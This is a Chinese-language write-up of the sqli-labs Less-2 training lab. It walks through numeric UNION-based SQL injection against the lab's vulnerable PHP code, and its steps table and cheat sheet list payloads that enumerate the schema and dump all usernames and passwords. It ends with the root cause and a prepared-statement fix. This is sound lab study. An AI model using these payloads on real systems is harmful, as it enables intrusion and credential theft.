# sqli-labs Less-2 Writeup

- 日期：2026-12-19
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8 · sqli-labs
- 类型：数字型注入 / 联合查询注入
- 状态：已完成

## 1. 一句话结论

本关和 Less-1 的唯一差别在于语句少了单引号，再像上次那样会导致语法错误只显示 welcome。漏洞点是 `$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";`。

## 2. 源码定位

页面接收：`GET /sqli-labs/Less-2/?id=____`

关键代码：

```php
24  $id=$_GET['id'];
32  $sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";
33  $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
34  $row = mysqli_fetch_array($result);
...
39  echo 'Your Login name:'. $row['username'];
41  echo 'Your Password:' .$row['password'];
```

我的理解：

- `$_GET['id']`：获取 URL 里面的 ID
- `WHERE id=$id`：比起 Less-1 少了单引号，此时再加单引号不能闭合，会导致语法错误，故不再加单引号；输入直接落在 SQL 的数值位置
- `mysqli_query(...)` / `mysqli_fetch_array(...)`：执行语句，只取第一行
- 页面 echo 的两个字段：回显第 2、3 列

（可选，自己验证用的）报错分支：

```php
47  print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
```

它在当前环境里为什么**看不到报错内容**：第 20 行 `error_reporting(0)` 把输出关掉了；同时 PHP 8.4 里 mysqli 默认在查询出错时抛 `mysqli_sql_exception` 异常，这是未捕获的致命错误，被 `error_reporting(0)` 压住不显示，页面就空白，第 47 行 `print_r` 分支根本走不到。想看报错：去掉 `error_reporting(0)`（会看到 Fatal error 异常信息），或在查询前加 `mysqli_report(MYSQLI_REPORT_OFF);` 让查询出错只返回 false，才会走到第 47 行。

## 3. 复现步骤

> 「参数」列只写 `id=` 后面的内容（本关不带单引号），方便别人复现。

| # | 目的 | 参数 | 页面回显 | 说明了什么 |
|---|---|---|---|---|
| 1 | 正常访问 | `1` | 正常输出 | 页面能够被正常访问 |
| 2 | 加单引号对照 | `1'` | 只有 welcome | 本关没有开引号可闭合，多出的单引号造成语法错误 |
| 3 | 真条件 | `1 and 1=1 --+` | 正常输出 | 1=1 是正确的，and 两边均为 1 故能正常输出 |
| 4 | 假条件 | `1 and 1=2 --+` | 只有 welcome | 1=2 是错误的，and 判断为 0，条件不成立查不到行 |
| 5 | 判断列数 | `1 order by 3 --+` / `1 order by 4 --+` | 3 正常输出，4 只有 welcome | 只有三列，所以 3 正常输出，4 语句错误 |
| 6 | 找回显位 | `-1 union select 1,2,3 --+` | username=2，password=3 | -1 本身查不到结果，union 拼上去一行 1,2,3，输出的就是这一行的第 2、3 列 |
| 7 | 查库名 | `-1 union select 1,database(),3 --+` | security，3 | 逻辑同 123，只是把第 2 列换成函数，select 时函数执行，回显库名 |
| 8 | 查表名 | `-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` | emails,uagents,referers,users | security 库里的四张表名 |
| 9 | 查列名 | `-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` | id,username,password | 限定当前库后只返回 users 的三列；不加 `table_schema=database()` 会把另外两张同名表一起查出来 |
| 10 | 取数据 | `-1 union select 1,group_concat(username,0x3a,password),3 from users --+` | 13 组账号密码 | 0x3a 是冒号的十六进制写法，输出结果为 账号:密码 |

## 4. 原理解释（不看笔记，用自己的话答）

1. 为什么 Less-2 不需要单引号闭合？`1'` 为什么反而整页空白？
   答：比起 Less-1 少了单引号，此时再加单引号不能闭合，会导致语法错误，故不再加单引号。
2. `and 1=1` 和 `and 1=2` 分别发生了什么？为什么能证明注入存在、且闭合方式是无引号的？
   答：`and 1=1` 完整输出；`and 1=2` 只有 welcome。证明注入存在是因为 `and 1=2` 真实影响了输出结果，若输入的 `id` 未被当成 SQL 解析，只会照常查 `id` 等于某字符串，输出不会变。闭合无引号是因为模板里 `id=` 后面没有开引号（Less-1 是 `id='$id'` 有开引号），所以不需要补引号。
3. 同样数出 3 列、回显位第 2、3 列，为什么和 Less-1 的结果一样？
   答：因为用的是同一张 `users` 表、同一条 `SELECT *`，页面也还是只取第一行、只打印 username 和 password 两列；数值型和字符型只是闭合方式不同，后面的步骤完全通用。
4. 为什么还是用 `-1` 而不是 `1`？
   答：因为只输出一行。`id=1` 时前半句就能查到 Dumb，union 拼的行排到第二行轮不到显示；`-1` 让前半句查空，union 行才排第一。
5. 这关里的 `--+` 能省略吗？试试 `?id=1 order by 3` 和 `?id=-1 union select 1,2,3`，结果说明什么？
   答：可以，`--+` 本质是一个好习惯，它能让后面的所有文字不再造成格式异常；自身作为文本末尾的时候自然就可以不用加。后面这两个结果一致，说明末尾 `--+` 可省略。
6. 页面标题写着“Error Based”，为什么这里看不到任何数据库报错信息？想看报错需要改哪些条件？
   答：`error_reporting(0)` 关掉了显示，而且 PHP 8 里 mysqli 出错会抛异常直接中止，第 47 行的 `print_r(mysqli_error())` 也走不到。想看报错可以删掉 `error_reporting(0)`（看到的是 Fatal error 异常信息），或在查询前加 `mysqli_report(MYSQLI_REPORT_OFF);` 才会走 print_r 分支。

## 5. 漏洞根因与修复

- 根因（一句话）：`$sql="SELECT * FROM users WHERE id=$id LIMIT 0,1";` 把 URL 输入原样拼进 SQL 的数值位置，输入里的 `and`、`union`、`order by` 被数据库当语法解析。
- 修复：预处理语句思路和 Less-1 一致，本关是数字型，PDO 写法是否需要调整类型？
  我的回答：不需要改任何一行。`WHERE id = ?` 照样成立，`?` 外面也不加引号；`execute([$id])` 传进去的即使是字符串，PDO/mysqli 也只把它当值参与比较，不参与 SQL 语法解析，所以注入串只会被当成一个普通值，查不到数据。

```php
$id = $_GET['id'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');

$stmt = $pdo->prepare('SELECT * FROM users WHERE id = ? LIMIT 1');
$stmt->execute([$id]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);

if ($row) {
    echo 'Your Login name: ' . $row['username'];
    echo '<br>';
    echo 'Your Password: ' . $row['password'];
} else {
    echo '用户不存在';
}
```

- 其他加固：与 Less-1 相同（密码加盐哈希存储、数据库账号只授业务库最小权限、关闭报错回显）。

## 6. 收获与遗留问题

- 收获：理解了“闭合”是由模板决定的——`id='$id'` 在字符串里要补 `'` 才能出来，`id=$id` 本来就在 SQL 里直接接就行；数字型多了一个 `and 1=1 / 1=2` 的判断手法，后面 order by、union、查 information_schema 的流程两类完全通用。
- 回看：报错注入还没实操过（知道 error_reporting(0) 会挡住显示，但怎么在能看到报错的环境里构造报错、用 updatexml/extractvalue 取数据，还没做过）；Less-1 的修复代码里某些函数细节也还需要复习。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-2/`，只贴 `id=` 后面的内容。

| 用途 | payload |
|---|---|
| 正常访问 | `1` |
| 错加引号对照 | `1'`（整页空白） |
| 真条件 / 假条件 | `1 and 1=1 --+` / `1 and 1=2 --+` |
| 判断列数 | `1 order by 3 --+`（正常）/ `1 order by 4 --+`（空白） |
| 找会回显的列 | `-1 union select 1,2,3 --+` |
| 查当前库 | `-1 union select 1,database(),3 --+` |
| 查库里的表 | `-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database() --+` |
| 查 `users` 的列 | `-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_schema=database() and table_name='users' --+` |
| 一次拖出全部账号密码 | `-1 union select 1,group_concat(username,0x3a,password),3 from users --+` |

要点备忘：
- 闭合方式：**无引号，直接接**（`id=$id`）；加 `'` 反而语法错误整页空白；
- 结果 3 列，回显位第 2、3 列，当前库 `security`；`--+` 在本关可省略；
- `-1` 让前半句查空，union 行才排到第一行被 `LIMIT 0,1` 取到；
- 修复同 Less-1：预处理 `prepare` + `?`，数字型不用改任何代码。
